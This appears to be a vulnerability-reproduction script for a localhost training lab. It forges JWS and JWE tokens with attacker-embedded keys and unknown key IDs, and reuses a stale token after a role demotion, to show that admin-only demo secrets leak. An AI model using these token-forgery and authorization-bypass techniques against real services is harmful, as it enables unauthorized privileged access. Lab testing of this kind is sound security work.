#!/usr/bin/env bash
# 脆弱な main ブランチで、4つの観点の欠陥が実際に起きることを確かめる（127.0.0.1 の演習環境専用）。
# 自分で作った鍵だけを使い、演習環境の API へ HTTP で送るだけ。外部へは何も送らない。
set -euo pipefail

cd "$(dirname "$0")/.."
PORT="${LAB_PORT:-26420}"
BASE_URL="http://127.0.0.1:${PORT}"
export LAB_PORT PORT

for cmd in curl python3; do
  command -v "$cmd" >/dev/null 2>&1 || { echo "ERROR: required command not found: ${cmd}" >&2; exit 2; }
done
# 偽造トークンはホストの python3 の cryptography で組み立てる（コンテナの中の物は使わない）
if ! python3 -c 'import cryptography' >/dev/null 2>&1; then
  echo "ERROR: the host python3 has no 'cryptography' package. Install it first (e.g. 'python3 -m pip install cryptography')." >&2
  exit 2
fi

echo "=== [0] Waiting for service readiness (${BASE_URL}/ready) ==="
ready_ok=0
for _ in $(seq 1 40); do
  resp="$(curl -fsS -m 2 "${BASE_URL}/ready" 2>/dev/null || true)"
  if printf '%s' "$resp" | python3 -c 'import sys,json; d=json.load(sys.stdin); sys.exit(0 if d.get("service")=="jusnity-jwk-trust-lab" and d.get("seed")=="jwk-trust-v1" else 1)' 2>/dev/null; then
    ready_ok=1; break
  fi
  sleep 1
done
if [[ "$ready_ok" -ne 1 ]]; then
  echo "ERROR: jusnity-jwk-trust-lab did not become ready on ${BASE_URL} (another service on this port?)" >&2
  exit 1
fi

python3 - <<'PY'
import importlib.util, sys

spec = importlib.util.spec_from_file_location("attack_lib", "scripts/_attack_lib.py")
al = importlib.util.module_from_spec(spec)
spec.loader.exec_module(al)


def fail(msg):
    sys.exit(f"FAIL: {msg}")


# 前提（正常系）：台帳上 admin の alice は秘密値を読め、member の bob は 403
admin = al.login("alice", "alice-demo-pass")
st, b = al.call("GET", "/api/admin/demo-secret", admin)
if st != 200 or not al.secret_leaked(b):
    fail(f"baseline: legitimate admin alice should read the demo secret, got {st} {b}")
member = al.login("bob", "bob-demo-pass")
st, _ = al.call("GET", "/api/admin/demo-secret", member)
if st != 403:
    fail(f"baseline: legitimate member bob should be refused (403), got {st}")
print("  baseline OK: admin reads demo secret, member is refused (403)")

print("=== [1] Layer 1: JWS verify falls back to the token-embedded jwk when the app passes no key ===")
# kid を付けず、ヘッダーに攻撃者の公開鍵（jwk）を同梱し、攻撃者の秘密鍵で署名、role=admin を名乗る
tok = al.forge_jws(role="admin", kid=None, embed_jwk=True)
st, b = al.call("GET", "/api/admin/demo-secret", tok)
if st != 200 or not al.secret_leaked(b):
    fail(f"expected forged no-kid token with embedded jwk to be accepted, got {st} {b}")
print(f"REPRODUCED Layer 1: forged token (no kid, attacker's jwk in header) read the demo secret (HTTP {st})")

print("=== [2] Layer 2: app treats an unknown kid as 'key rotating' and skips signature verification ===")
# 未知の kid（実行のたびに乱数）、jwk も付けない（ライブラリの層1とは無関係）。アプリが無検証で中身を信じるか
tok = al.forge_jws(role="admin", embed_jwk=False)
st, b = al.call("GET", "/api/admin/demo-secret", tok)
if st != 200 or not al.secret_leaked(b):
    fail(f"expected forged unknown-kid token (no jwk) to be accepted, got {st} {b}")
print(f"REPRODUCED Layer 2: forged token (unknown kid, no jwk, bad signature) read the demo secret (HTTP {st})")

print("=== [3] Layer 3: the JWE (encrypted) path has the same token-embedded-key fallback ===")
tok = al.forge_jwe(role="admin", embed_jwk=True)
st, b = al.call("GET", "/api/admin/demo-secret", tok)
if st != 200 or not al.secret_leaked(b):
    fail(f"expected forged JWE with embedded key to be accepted, got {st} {b}")
print(f"REPRODUCED Layer 3: forged encrypted token (unknown kid, attacker's key in header) read the demo secret (HTTP {st})")

print("=== [4] Layer 4: role is trusted from the token claim, not re-checked against the server ledger ===")
# dave は台帳上 admin。正規に発行された（署名正当・未失効の）トークンを取り、台帳で member に落とす。
dave = al.login("dave", "dave-demo-pass")
st, _ = al.call("PUT", "/api/admin/users/104/role", admin, {"role": "member"})
if st != 200:
    fail(f"could not demote dave in the ledger via the admin API, got {st}")
try:
    # dave の古いトークンはまだ role=admin を名乗る。台帳を見れば member なのに admin として通るか
    st, b = al.call("GET", "/api/admin/demo-secret", dave)
    if st != 200 or not al.secret_leaked(b):
        fail(f"expected dave's stale admin token to still read the demo secret, got {st} {b}")
    print(f"REPRODUCED Layer 4: dave's stale token (ledger now says member) still read the demo secret (HTTP {st})")
finally:
    al.call("PUT", "/api/admin/users/104/role", admin, {"role": "admin"})

print("ALL VULNERABILITY REPRODUCTION CHECKS PASSED")
PY
